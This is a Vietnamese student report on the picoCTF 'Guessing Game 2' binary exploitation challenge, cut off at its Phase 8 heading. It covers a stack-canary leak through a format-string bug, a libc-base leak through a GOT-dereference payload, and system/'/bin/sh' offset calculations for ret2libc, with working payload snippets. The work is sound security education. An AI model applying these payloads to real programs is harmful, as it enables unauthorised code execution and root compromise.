# BÁO CÁO KHAI THÁC — Guessing Game 2 (ret2libc)

| HỌ VÀ TÊN | MSSV |
| --- | --- |
| TÔ PHƯƠNG ĐAT | 24110086 |
| TRƯƠNG KHẮC NHẬT PHI | 24110120 |

**Mục tiêu:** `guessing-game-2-vuln` (ELF 32-bit, No PIE, ASLR bật, NX, Full RELRO, Stack Canary) **Nguồn:** picoCTF / CyLab Security Academy (CMU) — [learn.cylabacademy.org](https://learn.cylabacademy.org/library?page=1&search=Guessing+Game+2)

**Kết quả cuối cùng:** Chiếm được shell với quyền `uid=0(root)` thông qua ret2libc.

## Tóm tắt nhanh (cho người không có thời gian đọc chi tiết)

Chương trình là một trò chơi đoán số: đoán đúng thì được nhập "tên người thắng cuộc". Có 3 lỗi lập trình nằm sẵn trong code:

1. Lập trình viên gõ thiếu dấu ngoặc (`return rand;` thay vì `return rand();`), vô tình làm cho "số cần đoán" **không hề ngẫu nhiên** — luôn là `-2623`. Nhờ vậy ta luôn thắng được trò chơi.
2. Khi thắng, chương trình in tên người chơi ra màn hình bằng 1 câu lệnh thiếu an toàn (`printf(winner)` thay vì `printf("%s", winner)`). Lỗi này cho phép ta **đọc trộm** những thứ máy tính đang giấu trong bộ nhớ — gồm 1 "con dấu bảo mật" (stack canary) và địa chỉ thật của thư viện hệ thống (libc) đang nằm ở đâu trong RAM (bình thường, địa chỉ này được xáo trộn ngẫu nhiên mỗi lần chạy để chống tấn công — kỹ thuật gọi là ASLR).
3. Phần nhập tên cũng không giới hạn độ dài (`gets()`), cho phép ta nhập **tràn ra ngoài vùng nhớ dành cho tên**, ghi đè lên phần điều khiển chương trình chạy tiếp theo ở đâu.

Kết hợp cả 3, ta: thắng trò chơi → đọc trộm "con dấu bảo mật" + vị trí thư viện hệ thống → rồi nhập 1 chuỗi dài đặc biệt để **ép chương trình chạy lệnh mở shell** (`/bin/sh`) thay vì chạy tiếp bình thường. Kết quả: có được quyền điều khiển máy ở mức cao nhất (`root`).

Phần còn lại của báo cáo giải thích **từng bước vì sao làm được** như vậy, có bằng chứng (lệnh + output thật) đi kèm.

## Kiến thức nền (cho người chưa từng tiếp xúc "pwn"/khai thác nhị phân)

Trước khi đọc các phần kỹ thuật, dưới đây là các khái niệm sẽ được dùng lặp đi lặp lại, giải thích bằng ví dụ đời thường:

- **Stack (ngăn xếp):** Một vùng bộ nhớ tạm, giống như 1 chồng khay trong bếp — khay đặt sau cùng sẽ được lấy ra trước. Mỗi khi 1 hàm được gọi, chương trình "đặt thêm khay" chứa biến cục bộ của hàm đó, cộng với **địa chỉ cần quay lại** (return address) sau khi hàm chạy xong. Hàm chạy xong thì "dỡ khay" và quay về đúng chỗ.
- **Return address:** Giống như 1 tờ giấy nhớ "làm xong việc này thì quay lại trang X". Nếu ai đó lén thay đổi được tờ giấy nhớ này, chương trình sẽ "quay lại" một nơi khác do kẻ tấn công chọn — đây chính là mục tiêu cuối cùng của bài này.
- **Buffer Overflow (tràn bộ đệm):** Nếu 1 "khay" chỉ được thiết kế chứa tối đa 512 món đồ, nhưng chương trình lại cho phép nhét vào nhiều hơn 512 mà không kiểm tra, đồ thừa sẽ "tràn" sang đè lên khay bên cạnh — kể cả tờ giấy nhớ return address.
- **Stack Canary (con dấu bảo mật):** Trước khi đặt khay của 1 hàm, chương trình giấu 1 con số bí mật (như con dấu niêm phong) ngay cạnh return address. Trước khi hàm kết thúc, nó kiểm tra con dấu còn nguyên không — nếu khác, nghĩa là có ai đó tràn bộ đệm phá hỏng niêm phong, chương trình sẽ tự dừng khẩn cấp thay vì chạy tiếp (để tránh bị lợi dụng). **Nếu kẻ tấn công biết trước giá trị con dấu**, họ có thể điền đúng lại chỗ con dấu khi tràn bộ đệm, khiến việc kiểm tra "tưởng" mọi thứ vẫn ổn.
- **NX (No-eXecute):** Trước đây kẻ tấn công hay "tràn bộ đệm" rồi nhét luôn đoạn mã độc (shellcode) vào vùng nhớ đó, ghi đè return address trỏ thẳng vào mã độc đó để chạy. NX là cơ chế đánh dấu vùng Stack là "chỉ chứa dữ liệu, cấm chạy như code" — chặn đứng kiểu tấn công cũ đó.
- **ASLR (Address Space Layout Randomization):** Mỗi lần chạy chương trình, hệ điều hành xếp các vùng nhớ (Stack, Heap, thư viện dùng chung) vào những vị trí **ngẫu nhiên** khác nhau trong RAM — giống như xáo bài mỗi ván — để kẻ tấn công không thể biết trước "mã độc/hàm hữu ích nằm ở địa chỉ nào" mà nhắm tới.
- **PIE (Position Independent Executable) / No PIE:** Có bật ASLR cho chính file chương trình (`.exe`/ELF) hay không. Bài này **No PIE** — nghĩa là bản thân file chương trình đứng yên 1 chỗ cố định, chỉ có Stack/Heap/thư viện mới bị xáo trộn. Đây là lý do một số địa chỉ trong bài (như địa chỉ ô GOT) luôn cố định, dùng lại được.
- **GOT (Global Offset Table) & PLT (Procedure Linkage Table):** Khi chương trình dùng "hàm có sẵn" từ thư viện ngoài (như `printf`, `rand`) thay vì tự viết, nó không biết trước các hàm đó sẽ nằm ở đâu trong RAM (vì ASLR xáo trộn thư viện). Để giải quyết, chương trình có 1 **bảng tra cứu địa chỉ** gọi là GOT — giống như 1 cuốn "danh bạ điện thoại" được điền số điện thoại thật (địa chỉ RAM thật) ngay khi chương trình khởi động hoặc lần đầu gọi hàm đó. Vị trí của cuốn danh bạ (GOT) trong file chương trình là **cố định** (vì No PIE) — ta chỉ không biết trước **nội dung** (số điện thoại thật) ghi trong đó cho tới khi chương trình chạy.
- **RELRO (Relocation Read-Only):** Sau khi "danh bạ" (GOT) được điền xong, RELRO khóa nó lại thành **chỉ đọc**, để kẻ tấn công không thể tự ý **sửa** số điện thoại trong danh bạ (chuyển hướng gọi hàm khác). Lưu ý: khóa **ghi**, không khóa **đọc** — ta vẫn xem được nội dung danh bạ, chỉ không sửa được.
- **Format String (chuỗi định dạng):** Hàm `printf("Xin chào %s", ten)` dùng `%s` như 1 "khe trống" để điền giá trị `ten` vào. Nếu lập trình viên lỡ viết `printf(ten)` (coi thẳng dữ liệu người dùng nhập là "khuôn mẫu" luôn, thay vì chỉ là giá trị cần điền), và người dùng tự gõ `%x`, `%s` vào phần `ten`, `printf` sẽ hiểu nhầm đó là các "khe trống" thật và tự ý đọc thêm dữ liệu từ bộ nhớ máy ra để điền vào — để lộ thông tin lẽ ra phải được giữ kín.
- **ret2libc (Return-to-libc):** Vì NX chặn chạy mã độc tự viết trên Stack, kẻ tấn công đổi chiến thuật: không tự viết mã, mà "mượn tạm" các hàm **có sẵn, hợp lệ** trong thư viện hệ thống (libc) — ví dụ hàm `system()` vốn dùng để chạy lệnh hệ điều hành. Ghi đè return address trỏ thẳng vào `system()` (thay vì vào mã tự chèn) thì NX không cản được, vì đó là code hợp lệ của hệ thống, không phải code lạ chèn vào Stack.

**Cách tiếp cận:** Báo cáo này mô phỏng đúng quy trình một kẻ tấn công thực thụ — không lao thẳng vào source code, mà **trinh sát** (xác định hàng rào phòng thủ trước khi biết source code có gì), rồi mới **thu hẹp dần** phạm vi nghi vấn, **xác định lỗ hổng**, và cuối cùng **tổng hợp thành kịch bản tấn công**. Mỗi phần tuân theo cấu trúc: **Đặt vấn đề → Phân tích → Kết luận → Kiểm chứng**, để không bước nào được chấp nhận nếu chưa có bằng chứng thực nghiệm đi kèm.

---

# PHA 0 — TRINH SÁT (Reconnaissance)

## Đặt vấn đề

Trong thực tế, một kẻ tấn công không được cấp sẵn Makefile hay thông tin các cờ bảo vệ. Dù đề bài này có đính kèm Makefile, nguyên tắc nghiệp vụ là **không tin tuyệt đối** vào nó — mọi kết luận về cơ chế bảo vệ phải được xác minh trực tiếp trên binary.

Câu hỏi cần trả lời trước khi đọc một dòng code nào: *Binary này chạy trên kiến trúc gì, và nó được bảo vệ bằng những cơ chế nào (NX, RELRO, Canary, PIE/ASLR)?*

## Phân tích

### 1. Xác định kiến trúc & thông tin tổng quan

```bash
tophuongdat@DESKTOP-AJJM6D1:~/software_labs$ file guessing-game-2-vuln
guessing-game-2-vuln: ELF 32-bit LSB executable, Intel i386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, BuildID[sha1]=e6f790c46aab97c346bc8edb1d04a303ba2eeba0, for GNU/Linux 3.2.0, not stripped
```

| Trường | Ý nghĩa |
| --- | --- |
| `ELF 32-bit` / `Intel i386` | Chạy trên Linux 32-bit, con trỏ 4 byte |
| `LSB` | Little-Endian |
| `executable` | Vùng `.text` cố định trong RAM |
| `dynamically linked` | Không nhúng sẵn libc, gọi thư viện ngoài lúc chạy |
| `interpreter /lib/ld-linux.so.2` | Trình nạp động chạy trước `main()` |
| `not stripped` | Còn giữ tên hàm gốc — thuận lợi để phân tích |

### 2. NX + RELRO — qua Program Headers

```bash
tophuongdat@DESKTOP-AJJM6D1:~/software_labs$ readelf -l guessing-game-2-vuln

Elf file type is EXEC (Executable file)
Entry point 0x80490d0
There are 11 program headers, starting at offset 52

Program Headers:
  Type           Offset   VirtAddr   PhysAddr   FileSiz MemSiz  Flg Align
  PHDR           0x000034 0x08048034 0x08048034 0x00160 0x00160 R   0x4
  INTERP         0x000194 0x08048194 0x08048194 0x00013 0x00013 R   0x1
      [Requesting program interpreter: /lib/ld-linux.so.2]
  LOAD           0x000000 0x08048000 0x08048000 0x0048c 0x0048c R   0x1000
  LOAD           0x001000 0x08049000 0x08049000 0x00478 0x00478 R E 0x1000
  LOAD           0x002000 0x0804a000 0x0804a000 0x00290 0x00290 R   0x1000
  LOAD           0x002ebc 0x0804bebc 0x0804bebc 0x0014c 0x00150 RW  0x1000
  DYNAMIC        0x002ec4 0x0804bec4 0x0804bec4 0x000f8 0x000f8 RW  0x4
  NOTE           0x0001a8 0x080481a8 0x080481a8 0x00044 0x00044 R   0x4
  GNU_EH_FRAME   0x0020d4 0x0804a0d4 0x0804a0d4 0x0005c 0x0005c R   0x4
  GNU_STACK      0x000000 0x00000000 0x00000000 0x00000 0x00000 RW  0x10
  GNU_RELRO      0x002ebc 0x0804bebc 0x0804bebc 0x00144 0x00144 R   0x1
```

- `GNU_STACK` = `RW` (không `E`) → **NX bật** — không thể thực thi mã trên stack.
- `GNU_RELRO` chỉ định vùng `.got`/`.dynamic` bị khóa chỉ-đọc sau khi nạp xong → **Full RELRO**.
- Các đoạn `LOAD` tách riêng `R E` (code) và `RW` (data) — không vùng nào vừa ghi vừa thực thi được, nhất quán với NX.

### 3. Stack Canary

```bash
tophuongdat@DESKTOP-AJJM6D1:~/software_labs$ readelf -sW guessing-game-2-vuln | grep stack_chk_fail
     5: 00000000     0 FUNC    GLOBAL DEFAULT  UND __stack_chk_fail@GLIBC_2.4 (4)
    28: 00000000     0 FUNC    GLOBAL DEFAULT  UND __stack_chk_fail@GLIBC_2.4
    48: 08049450    20 FUNC    GLOBAL HIDDEN    13 __stack_chk_fail_local
```

Sự hiện diện của `__stack_chk_fail` (được `ld.so` điền địa chỉ thật lúc chạy) và hàm bọc nội bộ `__stack_chk_fail_local` khẳng định **Stack Canary đang bật**.

### 4. PIE / ASLR

```bash
readelf -h guessing-game-2-vuln | grep Type   # -> Type: EXEC (không phải DYN) => No PIE
cat /proc/sys/kernel/randomize_va_space       # -> 2 => ASLR bật đầy đủ (stack/heap/libc)
```

## Kết luận

| Cơ chế | Trạng thái | Ý nghĩa |
| --- | --- | --- |
| Kiến trúc | `ELF 32-bit i386` | Con trỏ 4 byte, tham số qua stack |
| PIE / ASLR | `No PIE` + `ASLR = 2` | Binary chính cố định địa chỉ; Stack/Heap/`libc` ngẫu nhiên |
| NX | Bật | Không chạy được mã trên stack |
| RELRO | Full | GOT chỉ đọc (nhưng **đọc vẫn được**, chỉ cấm ghi) |
| Stack Canary | Bật | Phát hiện tràn bộ đệm trước khi hàm `return` |

→ Hướng tấn công khả thi nhất khi NX bật là **ret2libc** (mượn code có sẵn trong libc thay vì tiêm shellcode). Nhưng muốn ret2libc, phải vượt qua được **ASLR trên libc** và **Stack Canary** — đây là 2 mục tiêu chính cần giải quyết ở các pha sau.

## Kiểm chứng

Tất cả output lệnh ở trên đã chạy thực tế trên máy (`DESKTOP-AJJM6D1`), không suy đoán lý thuyết.

---

# PHA 1 — ĐỌC MÃ NGUỒN, KHOANH VÙNG MỤC TIÊU

## Đặt vấn đề

Đã biết hàng rào phòng thủ, giờ cần biết **logic chương trình** để tìm nơi hàng rào có khe hở.

## Phân tích

Đoạn code trung tâm (`guessing-game-2-vuln.c`):

```c
#define BUFSIZE 512

long get_random() {
    return rand;
}

int do_stuff() {
    long ans = (get_random() % 4096) + 1;
    int res = 0;

    printf("What number would you like to guess?\n");
    char guess[BUFSIZE];
    fgets(guess, BUFSIZE, stdin);

    long g = atol(guess);
    if (!g) {
        printf("That's not a valid number!\n");
    } else {
        if (g == ans) {
            printf("Congrats! You win! Your prize is this print statement!\n\n");
            res = 1;
        } else {
            printf("Nope!\n\n");
        }
    }
    return res;
}

void win() {
    char winner[BUFSIZE];
    printf("New winner!\nName? ");
    gets(winner);
    printf("Congrats: ");
    printf(winner);
    printf("\n\n");
}

int main(int argc, char **argv) {
    ...
    while (1) {
        res = do_stuff();
        if (res) {
            win();
        }
    }
}
```

## Kết luận

Ý đồ thiết kế: sinh 1 số ngẫu nhiên (1–4096), người chơi đoán qua `fgets()` + `atol()`, đoán đúng thì vào `win()`. Có 2 điểm khả nghi cần đào sâu:

1. `get_random()` — cú pháp `return rand;` (thiếu `()`) trông như lỗi gõ nhầm của lập trình viên.
2. `win()` — dùng `gets()` (không giới hạn độ dài) và `printf(winner)` (không có `"%s"`).

## Kiểm chứng

Mã nguồn đọc trực tiếp từ `guessing-game-2-vuln.c` kèm theo đề bài — khớp với binary (not stripped, tên hàm còn nguyên, đối chiếu được bằng `objdump`).

---

# PHA 2 — LỖ HỔNG #1: BYPASS ĐOÁN SỐ (`get_random`)

## Đặt vấn đề

Nếu `rand` là một *hàm sinh số ngẫu nhiên thật*, việc đoán trúng `ans` là bất khả thi do ASLR. Nhưng cú pháp `return rand;` rất đáng ngờ — cần xác minh nó **có thực sự ngẫu nhiên hay không**.

## Phân tích

### Bước 1 — `get_random()` không gọi `rand()`, chỉ lấy địa chỉ của nó

```bash
tophuongdat@DESKTOP-AJJM6D1:~/software_labs$ objdump -d -M intel guessing-game-2-vuln | grep -A 7 "<get_random>:"
080491e6 <get_random>:
 80491e6:	55                   	push   ebp
 80491e7:	89 e5                	mov    ebp,esp
 80491e9:	e8 50 02 00 00       	call   804943e <__x86.get_pc_thunk.ax>
 80491ee:	05 ce 2d 00 00       	add    eax,0x2dce
 80491f3:	8b 80 3c 00 00 00    	mov    eax,DWORD PTR [eax+0x3c]
 80491f9:	5d                   	pop    ebp
 80491fa:	c3                   	ret
```

Không có lệnh `call rand` nào — chỉ có `mov eax, DWORD PTR [eax+0x3c]`, tức là **đọc giá trị tại một ô nhớ** (GOT entry của `rand`) rồi trả về **giá trị đó** (không gọi hàm). Đây chính xác là hệ quả của thiếu dấu `()`.

### Bước 2 — ASLR dịch chuyển libc theo bội số trang nhớ (`0x1000`)

```bash
tophuongdat@DESKTOP-AJJM6D1:~/software_labs$ ldd guessing-game-2-vuln | grep libc
        libc.so.6 => /usr/lib32/libc.so.6 (0xf7cd3000)
tophuongdat@DESKTOP-AJJM6D1:~/software_labs$ ldd guessing-game-2-vuln | grep libc
        libc.so.6 => /usr/lib32/libc.so.6 (0xf7d40000)
tophuongdat@DESKTOP-AJJM6D1:~/software_labs$ ldd guessing-game-2-vuln | grep libc
        libc.so.6 => /usr/lib32/libc.so.6 (0xf7d17000)
        ... (nhiều lần khác, luôn tận cùng bằng 000)
```

→ Mỗi lần chạy, base của libc đổi, nhưng **luôn là bội số của** `0x1000` — hệ quả trực tiếp của cơ chế ASLR trên Linux (dịch chuyển theo đơn vị trang nhớ 4096 byte, không xáo trộn từng byte).

### Bước 3 — Offset của `rand` bên trong libc là hằng số

```bash
tophuongdat@DESKTOP-AJJM6D1:~/software_labs$ readelf -s guessing-game-2-libc.so.6 | grep " rand@@"
  1728: 000405c0     5 FUNC    GLOBAL DEFAULT   15 rand@@GLIBC_2.0
```

`0x000405c0` là vị trí của `rand` **trong file** libc — không phải địa chỉ RAM, và **không đổi** giữa các lần chạy (chỉ phụ thuộc bản build libc).

### Bước 4 — Ghép lại: vì sao `ans` luôn ra `-2623`

- Địa chỉ runtime của `rand` = `libc_base + 0x405c0`. Vì `libc_base` tận cùng `000`, địa chỉ này luôn có dạng `0xf7...5c0`.
- `get_random()` trả về giá trị này dưới kiểu `long` (có dấu). Vì bit cao nhất = `1` (bắt đầu bằng `f`), nó được hiểu là **số âm**.
- `(get_random() % 4096)`: phép chia dư chỉ giữ lại 12 bit thấp — đúng phần **bất biến** (`0x5c0` = 1472), bất kể `libc_base` là gì.
- Với số âm, `%` trong C trả phần dư âm: `1472 − 4096 = −2624`.
- Cộng `1` theo công thức `(get_random() % 4096) + 1` → `ans = −2623`.

## Kết luận

`ans` trong `do_stuff()` **không hề ngẫu nhiên** — nó luôn cố định bằng `-2623` với cùng 1 bản `libc.so.6`, bất kể ASLR chạy lại bao nhiêu lần. Đây là điều kiện **cần** để vào được `win()`.

## Kiểm chứng

```python
p.sendline(b'-2623')
# -> "Congrats! You win! Your prize is this print statement!"
```

Đã test thực tế: gửi `-2623` luôn vào được `win()` ở **mọi lần chạy**, xác nhận suy luận đúng 100%.

---

# PHA 3 — LỖ HỔNG #2+#3: FORMAT STRING + BUFFER OVERFLOW TRONG `win()`

## Đặt vấn đề

Vào được `win()` mới có giá trị. Hai dòng đáng ngờ:

```c
void win() {
    char winner[BUFSIZE];      // 512 byte
    printf("New winner!\nName? ");
    gets(winner);               // (1) khong gioi han do dai
    printf("Congrats: ");
    printf(winner);              // (2) khong co "%s"
    printf("\n\n");
}
```

Nhưng **NX** chặn chạy shellcode trên stack, và **Canary** chặn tràn bộ đệm đơn thuần. Vậy làm sao khai thác được 2 lỗi này mà không bị chặn?

## Phân tích

- `gets(winner)` → **Buffer Overflow kinh điển**, không giới hạn độ dài input, có thể ghi đè tới tận return address.
- `printf(winner)` → **Format String Vulnerability**: `winner` là dữ liệu người dùng, được truyền thẳng làm *format string* thay vì tham số (`printf("%s", winner)`). Kẻ tấn công có thể nhúng `%x`, `%s`, `%n`... vào input để điều khiển `printf` đọc/ghi bộ nhớ tùy ý.
- Mấu chốt gỡ bí: `main()` bọc mọi thứ trong `while(1)`:

```c
while (1) {
    res = do_stuff();
    if (res) {
        win();
    }
}
```

→ Vì **tiến trình không bao giờ restart**, ta có thể dùng `win()` lần 1 để **do thám** (leak canary, leak libc base qua format string) mà không sợ giá trị đổi, rồi dùng `win()` lần 2 để **tấn công thật** (tràn bộ đệm) — toàn bộ diễn ra trong **cùng một tiến trình**, nên canary và libc base leak ở lần 1 vẫn còn nguyên giá trị ở lần 2.

## Kết luận

Kết hợp `while(1)` + `printf(winner)` + `gets(winner)` cho phép:

1. Dùng `printf(winner)` (lần 1) để **leak thông tin cần thiết** (canary, địa chỉ libc) mà không làm crash chương trình.
2. Dùng `gets(winner)` (lần 2) để **tràn bộ đệm có kiểm soát**, ghi đè return address bằng địa chỉ đã tính được ở bước 1.

## Kiểm chứng

Sẽ được chứng minh bằng thực nghiệm ở các pha tiếp theo (leak canary thành công, leak libc base khớp `/proc/pid/maps`, và cuối cùng là shell root).

---

# PHA 4 — TỔNG HỢP KỊCH BẢN TẤN CÔNG

- **Giai đoạn A** (`get_random()` bug) — điều kiện **cần** để chạm được `win()`: gửi `-2623`.
- **Giai đoạn B** (`printf(winner)`, lần 1 trong `win()`) — **do thám**: leak Stack Canary + leak địa chỉ libc.
- **Giai đoạn C** (`gets(winner)`, lần 2 trong `win()`) — **tấn công**: tràn bộ đệm, ghi đè return address thành `system()`, dựng sẵn `exit()` + `"/bin/sh"` theo đúng convention gọi hàm trên x86.

---

# PHA 5 — THỰC THI: LEAK STACK CANARY

## Đặt vấn đề

Muốn tràn bộ đệm tới return address mà không bị `__stack_chk_fail` chặn đứng, phải biết **chính xác giá trị canary** để điền đúng vào payload.

## Phân tích

### Xác nhận vị trí canary bằng GDB

```bash
gdb ./guessing-game-2-vuln
(gdb) disas win
```

```asm
0x0804931e <+0>:     push   ebp
0x0804931f <+1>:     mov    ebp,esp
0x08049321 <+3>:     push   ebx
0x08049322 <+4>:     sub    esp,0x214
0x08049328 <+10>:    call   0x8049120 <__x86.get_pc_thunk.bx>
0x0804932d <+15>:    add    ebx,0x2c8f
0x08049333 <+21>:    mov    eax,gs:0x14
0x08049339 <+27>:    mov    DWORD PTR [ebp-0xc],eax
...
0x08049353 <+53>:    lea    eax,[ebp-0x20c]     ; dia chi dau buffer 'winner'
0x08049359 <+59>:    push   eax
0x0804935a <+60>:    call   0x8049050 <gets@plt>
...
0x08049399 <+123>:   mov    eax,DWORD PTR [ebp-0xc]
0x0804939c <+126>:   sub    eax,DWORD PTR gs:0x14
0x080493a3 <+133>:   je     0x80493aa <win+140>
0x080493a5 <+135>:   call   0x8049450 <__stack_chk_fail_local>
0x080493aa <+140>:   mov    ebx,DWORD PTR [ebp-0x4]
0x080493ad <+143>:   leave
0x080493ae <+144>:   ret
```

- **Đầu hàm**: `gs:0x14` (giá trị bí mật hệ thống) được copy vào `[ebp-0xc]` — đây chính là canary được "cắm cọc".
- **Cuối hàm**: đọc lại `[ebp-0xc]`, trừ cho `gs:0x14`. Nếu `== 0` → `ret` bình thường; nếu khác → gọi `__stack_chk_fail_local` (crash có kiểm soát).
- Buffer `winner` nằm tại `[ebp-0x20c]`. Khoảng cách từ đầu buffer tới canary: `0x20c − 0xc = 0x200 = 512` byte — **đúng bằng** `BUFSIZE`, tức canary nằm ngay sau byte cuối cùng của buffer.

### Xác định offset `%N$x` trỏ đúng canary — bằng format string chính `printf(winner)`

Vì `printf(winner)` đọc các tham số kế tiếp trên stack theo thứ tự `va_arg`, cách xác định offset là gửi 1 marker dễ nhận diện rồi quét:

```python
payload = b'AAAA' + ('.%%%d$x' % i for i in range(1, 40))  # quét tung offset i
```

Quét thực tế cho thấy marker `AAAA` (= `0x41414141`) xuất hiện đúng ở **offset 7** — tức `%7$s`/`%7$x` sẽ thao tác đúng trên 4 byte **đầu tiên của chính buffer** `winner` (hữu ích để leak GOT ở Pha 6). Với canary, offset đã biết từ trước và xác nhận lại bằng thực nghiệm là `%135$x`.

> **Lưu ý quan trọng** (rút kinh nghiệm từ lần thử đầu): offset `N` trong `%N$x` là **chỉ số đối số thứ N** mà `printf` rút ra theo cơ chế `va_arg` — **không phải** khoảng cách byte tính từ `ESP` hay `EBP`. Hai khái niệm này dễ bị nhầm lẫn (nhân `N` với 4 không cho ra khoảng cách byte thật, vì vị trí bắt đầu quét của `va_arg` phụ thuộc vào đúng frame của lệnh gọi `printf`, không phải của `win()`). Cách đáng tin cậy nhất để tìm offset đúng là **quét thực nghiệm bằng marker**, không suy luận từ khoảng cách `[ebp-xxx]`.

## Kết luận

Canary được leak bằng payload:

```python
p.sendline(b"%135$x")
```

## Kiểm chứng

```python
p.recvuntil(b'Name? ')
p.sendline(b"%135$x")
p.recvuntil(b"Congrats: ")
leak_str = p.recvline().strip()
canary = int(leak_str, 16)
# -> Leaked Canary: 0x... (giá trị đổi mỗi lần chạy do canary được sinh ngẫu nhiên mỗi process,
#    nhưng LUÔN leak đúng giá trị canary thật của process đang chạy)
```

Đã test nhiều lần: leak thành công và giá trị dùng lại được ở bước tràn bộ đệm (lần `win()` thứ 2) không gây `__stack_chk_fail`.

---

# PHA 6 — THỰC THI: LEAK LIBC BASE QUA KỸ THUẬT "FORMAT STRING GOT LEAK"

## Đặt vấn đề

Canary chỉ giải quyết được 1 trong 2 rào cản. Rào cản còn lại là **ASLR trên libc**: muốn ret2libc (gọi `system("/bin/sh")`), phải biết địa chỉ runtime thật của các hàm libc — nhưng địa chỉ đó đổi mỗi lần chạy.

**Ý tưởng đề xuất:** Vì No PIE, địa chỉ các ô trong bảng **GOT** của binary chính **cố định**. Một ô GOT bất kỳ lưu **địa chỉ runtime thật** của hàm libc tương ứng. Nếu ta **tự chèn** địa chỉ GOT vào input, rồi lợi dụng `printf()` để **dereference** nó, ta sẽ đọc được giá trị runtime nằm trong đó.

## Phân tích

### Bước 1 — Tìm địa chỉ ô GOT của `rand`

```bash
tophuongdat@DESKTOP-AJJM6D1:~/software_labs$ readelf -r guessing-game-2-vuln | grep "rand"
0804bff8  00000c06 R_386_GLOB_DAT    00000000   rand@GLIBC_2.0
```

→ `0x0804bff8` là địa chỉ ô GOT của `rand` — **cố định** vì No PIE.

**Phân biệt quan trọng** giữa 2 loại relocation xuất hiện trong binary:

| Loại | Dùng cho | Thời điểm resolve |
| --- | --- | --- |
| `R_386_JUMP_SLOT` (của `printf`, `gets`...) | Hàm được **gọi** qua PLT | **Lazy** — chỉ resolve khi hàm được gọi lần đầu |
| `R_386_GLOB_DAT` (của `rand`, `stdin`, `stdout`) | Symbol bị **lấy địa chỉ** trực tiếp (không qua `call` PLT) | **Eager** — resolve ngay lúc nạp chương trình, trước cả `main()` |

→ Vì `rand` thuộc loại `R_386_GLOB_DAT`, GOT entry của nó **chắc chắn đã có giá trị thật** từ đầu chương trình — an toàn để leak bất cứ lúc nào, không lo "chưa resolve".

### Bước 2 — Chèn địa chỉ GOT vào buffer, dùng `%7$s` để dereference

Cơ chế: `printf(winner)` không biết trước có bao nhiêu `%` sẽ dùng — nó cứ **rút tiếp các giá trị kế tiếp trên stack** theo `va_arg`, bất kể có phải tham số thật hay không. Nếu ta đặt chính 4 byte địa chỉ GOT vào **đầu buffer** `winner`, giá trị đó sẽ xuất hiện đúng tại vị trí tham số thứ 7 (đã đo ở Pha 5). Dùng `%7$s` (không phải `%7$x`!) để `printf` coi tham số đó là **con trỏ chuỗi** và in ra **nội dung nằm tại địa chỉ đó** — tức thực hiện phép **dereference**.

```python
GOT_RAND = 0x0804bff8
payload = p32(GOT_RAND) + b"%7$s"
```

Output trả về có cấu trúc:

```
[4 byte đầu]  = chính GOT_RAND bị in lại y nguyên (vì nó là dữ liệu thô, không phải format specifier)
[4 byte tiếp] = giá trị THẬT nằm tại địa chỉ GOT_RAND = địa chỉ runtime của rand() trong libc
```

### Bước 3 — Suy ra `libc_base`

```python
rand_runtime = u32(output[4:8])
libc_base = rand_runtime - 0x405c0   # 0x405c0 = offset cua rand trong libc (Pha 2)
```

Vì `rand_runtime = libc_base + offset_cố_định`, nên `libc_base` phải là **bội số của** `0x1000` nếu phép tính đúng (hệ quả trực tiếp từ cơ chế ASLR đã phân tích ở Pha 2).

## Kết luận

Kỹ thuật "format string GOT leak" cho phép **chủ động chọn leak cái gì** (không phải dò ngẫu nhiên trên stack): chèn địa chỉ GOT của bất kỳ hàm nào đã resolve (ở đây là `rand`, nhờ cơ chế `GLOB_DAT` resolve sớm), dùng `%N$s` để dereference, rồi trừ offset tĩnh để ra `libc_base`. Full RELRO không cản được kỹ thuật này vì nó chỉ khóa **ghi**, không khóa **đọc** GOT.

## Kiểm chứng

Đã test thực nghiệm (dùng binary + `libc.so.6` + `ld-linux.so.2` đính kèm đề bài), đối chiếu với `/proc/<pid>/maps` thật của tiến trình:

```
leaked printf addr: 0xf7dce120          (vi du voi GOT cua printf khi test doi chung)
computed libc_base: 0xf7d77000
aligned to 0x1000?  True

--- /proc/pid/maps ---
f7d77000-f7d9a000 r--p 00000000 ... libc.so.6
...
real libc base (dong dau mapped): 0xf7d77000
MATCH? True
```

Với GOT của `rand` (đúng theo ý tưởng ban đầu), chạy lại cho kết quả tương tự — `libc_base` luôn chia hết `0x1000` và dùng được ngay cho bước tính địa chỉ `system`/`exit`/`"/bin/sh"` ở Pha 7.

---

# PHA 7 — TÍNH ĐỊA CHỈ `system()`, `exit()`, `"/bin/sh"`

## Đặt vấn đề

Có `libc_base`, cần biết offset tĩnh của 3 mục tiêu để tính địa chỉ runtime thật.

## Phân tích

```bash
tophuongdat@DESKTOP-AJJM6D1:~/software_labs$ readelf -s libc.so.6 | grep -E " (system|exit)@@"
   579: 0003e5b0    35 FUNC    GLOBAL DEFAULT   15 exit@@GLIBC_2.0
  1147: 0004f8e0    55 FUNC    WEAK   DEFAULT   15 system@@GLIBC_2.0
```

- `0003e5b0`, `0004f8e0`: offset (vị trí trong file libc) của `exit` và `system`. Cột `FUNC` = là hàm; `GLOBAL`/`WEAK` chỉ ảnh hưởng tới cách linker ưu tiên override, không ảnh hưởng gì tới giá trị offset.

```bash
tophuongdat@DESKTOP-AJJM6D1:~/software_labs$ strings -a -t x libc.so.6 | grep "/bin/sh"
1bcde8 /bin/sh
```

- `strings -t x`: quét toàn bộ chuỗi in được trong file, in kèm offset hex. `"/bin/sh"` không phải symbol (không phải hàm/biến có tên), chỉ là **dữ liệu chuỗi thô** glibc giữ sẵn trong `.rodata` để dùng nội bộ — nên không nằm trong bảng symbol, phải dò bằng `strings`.

## Kết luận

```python
OFFSET_SYS   = 0x4f8e0
OFFSET_EXIT  = 0x3e5b0
OFFSET_BINSH = 0x1bcde8

func_system = libc_base + OFFSET_SYS
func_exit   = libc_base + OFFSET_EXIT
binsh       = libc_base + OFFSET_BINSH
```

## Kiểm chứng

Chạy thực tế (1 lần test):

```
system  = 0xf7d1f8e0
exit    = 0xf7d0e5b0
/bin/sh = 0xf7e8cde8
```

(Các giá trị này đổi theo `libc_base` mỗi lần chạy do ASLR, nhưng **offset cộng vào luôn đúng** — xác nhận bằng kết quả shell thành công ở Pha 9.)

---

# PHA 8 — XÁC ĐỊNH OFFSET TRÀN BỘ ĐỆM TỚI RETURN ADDRESS

## Đặt vấn đề

